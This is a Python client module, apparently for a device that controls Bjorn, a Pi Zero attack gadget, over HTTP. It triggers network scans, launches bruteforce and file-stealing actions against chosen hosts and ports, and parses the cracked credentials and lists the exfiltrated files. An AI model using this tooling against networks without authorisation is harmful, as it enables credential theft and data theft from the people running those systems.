"""bjorn.py — the Q's HTTP client for driving Bjorn (the Pi Zero cyber-gadget).

Bjorn runs a plain http.server on :8000 (its webapp.py). The Q reaches it over the
USB-gadget link (default 172.20.2.1) or Wi-Fi (bjorn.local). Real control surface
(read straight out of Bjorn's webapp.py / utils.py):

  POST /start_orchestrator       run the engine. In manual_mode it SCANS + fills netkb
                                 but does NOT auto-attack (our recon step).
  POST /stop_orchestrator        stop the engine.
  POST /execute_manual_attack    body {"ip","port","action"} — run ONE action on ONE
                                 host:port (the decision-gated attack primitive).
  GET  /netkb_data_json          the network knowledge base (hosts/ports/vulns) as JSON.
  GET  /list_credentials         cracked credentials.
  GET  /download_file?...        exfiltrated loot.
  POST /save_config  (body=shared_config.json) / GET /load_config   — scoping/manual_mode.

Action class names (from Bjorn's actions/): SSHBruteforce, SMBBruteforce, FTPBruteforce,
  TelnetBruteforce, RDPBruteforce, SQLBruteforce, StealFilesSSH, StealFilesSMB,
  StealFilesFTP, StealFilesRDP, StealFilesTelnet, StealDataSQL.

Stdlib only (urllib) — the Q's app container has no extra HTTP deps guaranteed.
NOTE: the scan-only-in-manual_mode behaviour and the exact netkb JSON shape are read
from Bjorn's source; verify live once the Q + Bjorn are both on the hotspot.
"""
import json
import os
import re
import urllib.error
import urllib.request

# NB: the app runs in a container that can't resolve mDNS 'bjorn.local', so default
# to Bjorn's hotspot IP. It's DHCP-assigned (currently .3); override with BJORN_URL.
BJORN_URL = os.environ.get("BJORN_URL", "http://172.20.10.3:8000").rstrip("/")
TIMEOUT = float(os.environ.get("BJORN_TIMEOUT", "15"))


def _get(path: str) -> str:
    with urllib.request.urlopen(BJORN_URL + path, timeout=TIMEOUT) as r:
        return r.read().decode("utf-8", "replace")


def _post(path: str, obj=None, timeout=None) -> str:
    data = json.dumps(obj).encode() if obj is not None else b""
    req = urllib.request.Request(BJORN_URL + path, data=data, method="POST",
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=timeout or TIMEOUT) as r:
        return r.read().decode("utf-8", "replace")


def reachable() -> bool:
    try:
        _get("/get_web_delay")
        return True
    except (urllib.error.URLError, OSError):
        return False


def scan_now() -> str:
    """Trigger a SCAN-ONLY recon via our added /scan_now endpoint — runs the network
    scanner once and fills netkb, with NO attack loop. Blocks until the scan finishes
    (~20-30 s on the Pi Zero), so it uses a long timeout. (NB: /start_orchestrator would
    scan AND auto-attack, so we never use it for recon.)"""
    return _post("/scan_now", timeout=90)


def stop() -> str:
    return _post("/stop_orchestrator")


def netkb() -> dict:
    """Network knowledge base. Bjorn returns {"ips":[...], "ports":{ip:[...]},
    "actions":[...]}. Returns {} on failure."""
    try:
        data = json.loads(_get("/netkb_data_json"))
        return data if isinstance(data, dict) else {}
    except (ValueError, json.JSONDecodeError, urllib.error.URLError, OSError):
        return {}


def attack(ip: str, port, action: str) -> str:
    """Run ONE action (e.g. 'SSHBruteforce', 'StealFilesSSH') on ONE host:port.
    The decision-gated attack primitive — target + action are chosen explicitly."""
    return _post("/execute_manual_attack",
                 {"ip": str(ip), "port": str(port), "action": action})


def credentials() -> str:
    try:
        return _get("/list_credentials")
    except (urllib.error.URLError, OSError) as e:
        return f"(could not read credentials: {e})"


def cracked(ip: str = "", port: str = "") -> str:
    """Cracked creds as 'user:pass on ip:port', filtered by ip AND port. Port matters:
    multiple services share one IP (:22/:2201/:3306/:445), so an IP-only match would
    report a different port's crack.

    /list_credentials renders one <table> per service and their COLUMNS DIFFER:
      ssh/ftp/rdp/telnet: MAC, IP, Host, User, Password, Port   (6 cols)
      sql:                IP, User, Password, Port, Database     (5 cols, no MAC/Host)
      smb:                MAC, IP, Host, Share, User, Password, Port (7 cols)
    So map each table's columns by HEADER NAME (not a fixed index) -- otherwise SMB's
    extra Share column and SQL's missing MAC column shift Port and the match silently
    fails (which made the brief wrongly report a real crack as 'held')."""
    try:
        html = _get("/list_credentials")
    except (urllib.error.URLError, OSError):
        return ""
    lines = []
    for block in re.split(r"<table", html, flags=re.S):        # one block per table
        rows = re.findall(r"<tr>(.*?)</tr>", block, re.S)
        if not rows:
            continue
        hdr = [re.sub(r"<[^>]*>", "", c).strip().lower()
               for c in re.findall(r"<th>(.*?)</th>", rows[0], re.S)]
        if not hdr:
            continue

        def idx(*names):
            for n in names:
                if n in hdr:
                    return hdr.index(n)
            return -1

        i_ip, i_user, i_pass, i_port = (idx("ip address", "ips", "ip"),
                                        idx("user", "username"),
                                        idx("password", "pass"),
                                        idx("port"))
        if min(i_ip, i_user, i_pass, i_port) < 0:
            continue
        for tr in rows[1:]:
            cells = [re.sub(r"<[^>]*>", "", c).strip()
                     for c in re.findall(r"<td>(.*?)</td>", tr, re.S)]
            if len(cells) <= max(i_ip, i_user, i_pass, i_port):
                continue
            c_ip, c_user, c_pass, c_port = (cells[i_ip], cells[i_user],
                                            cells[i_pass], cells[i_port])
            if not (c_user and c_pass):
                continue
            if ip and c_ip != ip:
                continue
            if port and c_port != str(port):
                continue
            lines.append(f"{c_user}:{c_pass} on {c_ip}:{c_port}")
    return "; ".join(dict.fromkeys(lines))      # dedupe, keep order


def _leaf_files(node, acc):
    if isinstance(node, list):
        for n in node:
            _leaf_files(n, acc)
    elif isinstance(node, dict):
        if node.get("is_directory"):
            _leaf_files(node.get("children") or [], acc)
        elif node.get("name"):
            acc.append((node["name"], node.get("path", "")))


# Exfiltrated loot is filed under data_stolen/<service>/<mac>_<ip>/..., so map the
# attacked port to its loot sub-dir to report only THAT protocol's files (otherwise a
# single steal would list every service's loot for the host).
_LOOT_DIR = {"21": "ftp", "22": "ssh", "2201": "ssh", "2202": "ssh", "23": "telnet",
             "139": "smb", "445": "smb", "3306": "sql", "1433": "sql", "3389": "rdp"}


def loot(ip: str = "", port: str = "") -> str:
    """Names of exfiltrated files via /list_files, filtered by ip in the path AND (when the
    port maps to a known loot dir) by that service's sub-dir, so each steal reports only
    its own protocol's files."""
    try:
        data = json.loads(_get("/list_files"))
    except (ValueError, json.JSONDecodeError, urllib.error.URLError, OSError):
        return ""
    acc = []
    _leaf_files(data, acc)
    svc = _LOOT_DIR.get(str(port))
    names = [n for (n, p) in acc
             if (not ip or ip in p) and (not svc or ("/" + svc + "/") in p)]
    return ", ".join(dict.fromkeys(names))


# Which open ports are worth calling out (service name per Bjorn's attack reach).
_SVC = {"21": "ftp", "22": "ssh", "23": "telnet", "139": "smb", "445": "smb",
        "3389": "rdp", "1433": "mssql", "3306": "mysql", "5432": "postgres"}


def summarize_netkb(data: dict) -> str:
    """Compact, human-readable recon brief from the {ips, ports} netkb."""
    ips = data.get("ips") or []
    ports = data.get("ports") or {}
    if not ips:
        return "Bjorn sees no hosts on the network yet (run a scan first)"
    out = []
    for ip in ips:
        pl = [str(p) for p in (ports.get(ip) or [])]
        if pl:
            named = [f"{p} ({_SVC[p]})" if p in _SVC else p for p in pl]
            out.append(f"{ip}: " + ", ".join(named))
        else:
            out.append(f"{ip}: no open ports")
    return f"{len(ips)} host(s) on the network — " + " | ".join(out)
